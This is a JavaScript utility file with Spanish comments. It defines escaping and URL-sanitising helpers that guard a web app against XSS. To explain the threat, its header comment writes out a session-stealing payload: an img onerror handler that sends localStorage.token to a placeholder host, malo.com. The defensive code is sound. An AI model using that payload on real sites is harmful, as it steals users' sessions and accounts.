// js/seguridad.js — Escapado de contenido escrito por los usuarios
//
// Qué problema resuelve:
// Media web se dibuja con `elemento.innerHTML = \`...${dato}...\``. Si ese
// `dato` lo escribió una persona (el nombre de un estudiante, el título de
// un trabajo, un comentario del muro) y contiene etiquetas HTML, el
// navegador NO las muestra como texto: las ejecuta.
//
// Es decir, alguien que se registre con el nombre
//     <img src=x onerror="fetch('https://malo.com?s='+localStorage.token)">
// le roba la sesión a cualquier profesor que abra la lista de estudiantes.
// Eso se llama XSS y es la forma más común de reventar una web.
//
// El servidor ya limpia lo que entra (backend/middleware/security.js), pero
// esa limpieza funciona por lista negra: quita lo que sabe reconocer. La
// defensa fiable es la de aquí, al pintar: convertir los caracteres que
// tienen significado en HTML (< > & " ') en su versión inofensiva, para que
// se vean como texto y nada más.
//
// Uso:
//   <script src="/js/seguridad.js"></script>
//
//   el.innerHTML = `<h3>${escapeHTML(trabajo.titulo)}</h3>`;
//   el.innerHTML = `<img src="${escapeAttr(url)}" alt="">`;
//
// Y cuando no haga falta HTML, lo más seguro sigue siendo:
//   el.textContent = trabajo.titulo;

(function (global) {
    "use strict";

    // Tabla de sustitución. Se escapan también la comilla simple y la doble
    // porque el dato puede caer dentro de un atributo (src="...", title='...').
    var MAPA = {
        "&": "&amp;",
        "<": "&lt;",
        ">": "&gt;",
        '"': "&quot;",
        "'": "&#39;",
        "`": "&#96;",
        "=": "&#61;"
    };

    /**
     * Convierte un valor en texto seguro para meter entre etiquetas HTML.
     * `null` y `undefined` devuelven cadena vacía, que es lo que se quiere al
     * pintar un campo opcional.
     *
     * @param {*} valor
     * @returns {string}
     */
    function escapeHTML(valor) {
        if (valor === null || valor === undefined) return "";
        return String(valor).replace(/[&<>"'`=]/g, function (ch) {
            return MAPA[ch];
        });
    }

    /**
     * Igual que escapeHTML, pensado para el valor de un atributo.
     * Es la misma función: se mantiene con otro nombre porque en el código
     * que la lee deja claro dónde va a parar el dato.
     *
     * @param {*} valor
     * @returns {string}
     */
    function escapeAttr(valor) {
        return escapeHTML(valor);
    }

    /**
     * Limpia una URL antes de ponerla en un href o un src.
     *
     * Escapar no basta aquí: `javascript:alert(1)` no lleva ningún carácter
     * especial y aun así ejecuta código al pulsar el enlace. Solo se dejan
     * pasar las rutas del propio sitio y las direcciones http(s).
     *
     * @param {*} valor
     * @returns {string} la URL, o "" si no es de fiar
     */
    function urlSegura(valor) {
        if (!valor) return "";
        var s = String(valor).trim();

        // Rutas del propio sitio: /imagenes/foto.webp, ./algo, ../algo
        if (/^[./]/.test(s) && !s.startsWith("//")) return escapeAttr(s);

        // data: solo para imágenes incrustadas, nunca para text/html
        if (/^data:image\/(png|jpe?g|gif|webp|avif);base64,/i.test(s)) return escapeAttr(s);

        try {
            var u = new URL(s, global.location ? global.location.origin : undefined);
            if (u.protocol === "http:" || u.protocol === "https:") return escapeAttr(u.href);
        } catch (e) { /* URL inválida: cae al return de abajo */ }

        return "";
    }

    /**
     * Plantilla etiquetada que escapa cada valor interpolado.
     * Evita tener que acordarse de llamar a escapeHTML en cada hueco:
     *
     *   el.innerHTML = seguro`<h3>${titulo}</h3><p>${descripcion}</p>`;
     *
     * Si en algún hueco hace falta HTML de verdad (por ejemplo una lista ya
     * construida y escapada), se marca con `crudo(...)`.
     *
     * @param {TemplateStringsArray} trozos
     * @param {...*} valores
     * @returns {string}
     */
    function seguro(trozos, ...valores) {
        var salida = trozos[0];
        for (var i = 0; i < valores.length; i++) {
            var v = valores[i];
            salida += (v && v.__html !== undefined ? v.__html : escapeHTML(v)) + trozos[i + 1];
        }
        return salida;
    }

    /**
     * Marca un fragmento como HTML ya seguro, para que `seguro` no lo escape.
     * Úsalo solo con HTML que hayas construido tú, nunca con datos del
     * usuario sin pasar.
     *
     * @param {string} html
     * @returns {{__html: string}}
     */
    function crudo(html) {
        return { __html: String(html) };
    }

    global.escapeHTML = escapeHTML;
    global.escapeAttr = escapeAttr;
    global.urlSegura = urlSegura;
    global.seguro = seguro;
    global.crudo = crudo;

    global.Seguridad = {
        escapeHTML: escapeHTML,
        escapeAttr: escapeAttr,
        urlSegura: urlSegura,
        seguro: seguro,
        crudo: crudo
    };
})(typeof window !== "undefined" ? window : globalThis);
